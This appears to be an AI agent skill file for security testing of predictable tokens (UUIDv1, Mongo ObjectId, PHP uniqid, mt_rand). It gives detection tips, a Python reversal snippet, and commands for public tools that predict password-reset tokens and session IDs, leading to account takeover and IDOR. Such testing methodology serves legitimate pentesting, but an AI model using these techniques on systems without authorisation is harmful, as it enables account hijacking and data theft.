---
name: insecure-randomness
description: "Predictable token/ID testing. Use when a security value (reset token, session id, API key, object id) looks time-based or sequential: UUIDv1, Mongo ObjectId, uniqid, mt_rand."
metadata:
  user-invocable: "true"
---

# Insecure Randomness

## Shortcut
Identify the generator from the token's shape, then predict/reconstruct it. UUIDv1 = time+MAC (predictable), Mongo ObjectId = timestamp+machine+counter (sequential), `uniqid()` = reversible timestamp, PHP `mt_rand()` = recoverable from 2 outputs. For time-based reset tokens, use the sandwich attack (reset-tolkien) to bracket the generation time.

## Detection
- UUID: 3rd group starts with `1` = v1 (time-based, attackable); `4` = v4 (random, usually safe).
- 24-hex = Mongo ObjectId; `[8hex][5hex]` = PHP `uniqid`; two integers from one endpoint may expose `mt_rand` state.
- False positives: v4 UUIDs, CSPRNG output, or HMAC'd tokens are not predictable — don't burn time on them. Confirm low entropy first.

## Payloads
UUIDv1 predict (needs one sample + rough time):
```ps1
guidtool -i 95f6e264-bb00-11ec-8833-00155d01ef00    # extract time/MAC/clockseq
guidtool <uuid> -t '2021-11-17 18:03:17' -p 10000   # generate candidates
```
Mongo ObjectId (sequential -> IDOR):
```ps1
./mongo-objectid-predict 5ae9b90a2c144b9def01ec37
```
PHP uniqid reverse (timestamp):
```py
def rev(v): return float(f"{int(v[:8],16)}.{int(v[8:],16)}")   # 6659cea087cd6 -> ts
```
mt_rand seed/state recovery:
```ps1
./reverse_mt_rand.py 712530069 674417379 123 1     # ambionics/mt_rand-reverse
```

## Bypasses
- Reset token = time-based: capture your own token + server `Date`, then sandwich the victim's generation window:
```ps1
reset-tolkien sandwich 660430516ffcf -bt <before_ts> -et <after_ts> --token-format=uniqid
```

## Escalation & Impact
- Predict a victim's password-reset token -> 0-click ATO. Predict session id -> session hijack. Sequential ObjectId -> IDOR/data enumeration.
- Demonstrate by generating a valid token/ID for an account you don't own and using it.

## Tools
- [guidtool](https://github.com/intruder-io/guidtool), [mongo-objectid-predict](https://github.com/andresriancho/mongo-objectid-predict), [mt_rand-reverse](https://github.com/ambionics/mt_rand-reverse), [reset-tolkien](https://github.com/AethliosIK/reset-tolkien).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Randomness
- https://www.intruder.io/research/in-guid-we-trust
